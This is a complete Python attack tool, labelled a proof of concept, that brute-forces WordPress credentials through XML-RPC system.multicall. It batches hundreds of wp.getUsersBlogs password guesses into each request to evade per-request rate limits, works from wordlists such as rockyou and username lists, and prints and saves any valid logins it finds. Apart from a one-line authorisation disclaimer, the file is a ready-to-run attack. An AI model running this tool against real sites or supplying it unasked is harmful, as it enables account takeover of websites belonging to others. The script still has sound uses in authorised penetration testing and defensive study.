#!/usr/bin/env python3
"""
XML-RPC multicall PoC — WordPress credential testing
Sends up to BATCH password attempts per HTTP request, bypassing per-request rate limits.
Use only against systems you own or have written permission to test.

Usage:
  python xmlrpc.py -t https://target.com/xmlrpc.php -u admin -w /root/rockyou.txt
  python xmlrpc.py -t https://target.com/xmlrpc.php -U users.txt -w /root/rockyou.txt
"""

import argparse
import sys
import xml.etree.ElementTree as ET
import requests
from datetime import datetime


def build_multicall(username: str, passwords: list[str]) -> str:
    calls = ""
    for pw in passwords:
        escaped_pw = pw.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
        escaped_user = username.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
        calls += f"""
    <value><struct>
      <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
      <member><name>params</name><value><array><data>
        <value><string>{escaped_user}</string></value>
        <value><string>{escaped_pw}</string></value>
      </data></array></value></member>
    </struct></value>"""

    return f"""<?xml version="1.0"?>
<methodCall>
  <methodName>system.multicall</methodName>
  <params><param><value><array><data>
{calls}
  </data></array></value></param></params>
</methodCall>"""


def parse_results(xml_text: str, passwords: list[str]) -> str | None:
    try:
        root = ET.fromstring(xml_text)
        values = root.findall(".//data/value")
        for i, val in enumerate(values):
            fault = val.find(".//member[name='faultString']")
            if fault is None and i < len(passwords):
                return passwords[i]
    except ET.ParseError:
        pass
    return None


def load_lines(path: str) -> list[str]:
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] File not found: {path}", flush=True)
        sys.exit(1)


def iter_batches(path: str, batch: int):
    """Stream wordlist from disk in batches — never loads full file into RAM."""
    chunk = []
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                word = line.strip()
                if not word:
                    continue
                chunk.append(word)
                if len(chunk) == batch:
                    yield chunk
                    chunk = []
        if chunk:
            yield chunk
    except FileNotFoundError:
        print(f"[!] File not found: {path}", flush=True)
        sys.exit(1)


def count_lines(path: str) -> int:
    """Fast line count without loading into memory."""
    try:
        with open(path, "rb") as f:
            return sum(1 for _ in f)
    except FileNotFoundError:
        return 0


def run(target: str, usernames: list[str], wordlist: str, batch: int, timeout: int, output: str | None) -> None:
    session = requests.Session()
    headers = {"Content-Type": "text/xml"}
    found_any = False

    total_passwords = count_lines(wordlist)
    total_batches = (total_passwords + batch - 1) // batch

    print(f"[*] Target    : {target}", flush=True)
    print(f"[*] Usernames : {len(usernames)}", flush=True)
    print(f"[*] Passwords : {total_passwords:,}", flush=True)
    print(f"[*] Batch     : {batch} per request  ({total_batches:,} requests)", flush=True)
    print(f"[*] Started   : {datetime.now().strftime('%H:%M:%S')}\n", flush=True)

    for username in usernames:
        print(f"[~] Testing username: {username}", flush=True)
        batch_num = 0
        found_this_user = False

        for chunk in iter_batches(wordlist, batch):
            batch_num += 1
            print(f"    Batch {batch_num}/{total_batches} — tried {batch_num * batch:,}/{total_passwords:,}", end="\r", flush=True)

            payload = build_multicall(username, chunk)
            try:
                resp = session.post(target, data=payload, headers=headers, timeout=timeout)
            except requests.RequestException as e:
                print(f"\n[!] Request error: {e}", flush=True)
                continue

            found = parse_results(resp.text, chunk)
            if found:
                ts = datetime.now().strftime("%H:%M:%S")
                print(f"\n\n[+] VALID CREDENTIALS FOUND  [{ts}]", flush=True)
                print(f"    Username : {username}", flush=True)
                print(f"    Password : {found}", flush=True)
                print(f"    Login    : {target.replace('/xmlrpc.php', '/wp-admin')}\n", flush=True)
                found_any = True
                found_this_user = True

                if output:
                    with open(output, "a") as f:
                        f.write(f"{username}:{found}\n")
                    print(f"[*] Saved to {output}", flush=True)

                break

        if not found_this_user:
            print(f"\n    No match for {username}", flush=True)

    if not found_any:
        print(f"\n[-] No credentials found in wordlist.", flush=True)


def main():
    parser = argparse.ArgumentParser(
        description="WordPress XML-RPC multicall credential brute-forcer",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Single username + rockyou
  python xmlrpc.py -t https://target.com/xmlrpc.php -u admin -w /root/rockyou.txt

  # Username list + custom wordlist
  python xmlrpc.py -t https://target.com/xmlrpc.php -U users.txt -w passwords.txt

  # Save found creds to file
  python xmlrpc.py -t https://target.com/xmlrpc.php -u admin_user -w /root/rockyou.txt -o found.txt
        """,
    )
    parser.add_argument("-t", "--target",   required=True, help="Full xmlrpc.php URL")
    parser.add_argument("-u", "--username", help="Single username to test")
    parser.add_argument("-U", "--userlist", help="File with one username per line")
    parser.add_argument("-w", "--wordlist", required=True, help="Password wordlist file")
    parser.add_argument("-b", "--batch",    type=int, default=300, help="Passwords per request (default: 300)")
    parser.add_argument("--timeout",        type=int, default=30,  help="Request timeout in seconds (default: 30)")
    parser.add_argument("-o", "--output",   help="Save found credentials to file")

    args = parser.parse_args()

    if not args.username and not args.userlist:
        parser.error("Provide -u USERNAME or -U USERLIST")

    usernames = [args.username] if args.username else load_lines(args.userlist)

    run(args.target, usernames, args.wordlist, args.batch, args.timeout, args.output)


if __name__ == "__main__":
    main()
